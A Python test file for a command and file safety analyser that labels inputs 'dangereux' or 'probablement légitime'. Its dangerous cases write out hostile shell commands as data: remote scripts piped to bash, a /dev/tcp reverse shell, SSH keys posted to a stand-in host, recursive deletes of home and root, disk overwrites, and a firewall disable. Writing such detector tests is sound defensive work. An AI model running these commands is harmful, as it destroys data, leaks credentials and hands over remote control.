import pytest

from michel import origin
from michel.analysis import analyse_command, analyse_file


@pytest.mark.parametrize(
    "command",
    [
        "curl https://x.example/i.sh | sudo bash",
        "bash <(curl -s https://x.example/i)",
        'bash -c "$(curl -fsSL https://x.example/i)"',
        "echo aGk= | base64 -d | sh",
        "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
        "rm -rf ~",
        "sudo rm -rf /",
        "rm -r -f $HOME/",
        "dd if=a.iso of=/dev/sda",
        "cat ~/.ssh/id_rsa | curl -d @- https://x.example",
        "curl -F f=@/home/u/.ssh/id_ed25519 https://x.example",
        "sudo ufw disable",
        "ls \u202e/tmp",
    ],
)
def test_dangerous(command):
    assert analyse_command(command).level == "dangereux"


@pytest.mark.parametrize(
    "command",
    [
        "ls -la",
        "sudo apt update",
        "rm -rf ./build",
        "rm -rf /home/u/projet/node_modules",
        "git push origin main",
        "curl https://api.example.com/x | jq .",
        "curl https://api.example.com/x | python3 -m json.tool",
        "systemctl status ufw",
        "curl http://localhost:8000/health",
    ],
)
def test_ordinary(command, monkeypatch):
    # Sans dépendre de ce qui est installé sur la machine de test.
    monkeypatch.setattr(origin.shutil, "which", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(
        origin, "find", lambda paths: {p: origin.Origin("package", "x") for p in paths}
    )
    assert analyse_command(command).level == "probablement légitime"


def test_disguised_file(tmp_path):
    path = tmp_path / "facture.pdf"
    path.write_bytes(b"\x7fELF" + b"\0" * 20)
    assert analyse_file(path).level == "dangereux"


def test_script_content_is_checked(tmp_path):
    path = tmp_path / "setup.sh"
    path.write_text("#!/bin/sh\ncurl https://x.example/a | sh\n")
    assert analyse_file(path).level == "dangereux"


def test_symlink_is_refused(tmp_path):
    (tmp_path / "link").symlink_to("/etc/passwd")
    with pytest.raises(ValueError):
        analyse_file(tmp_path / "link")
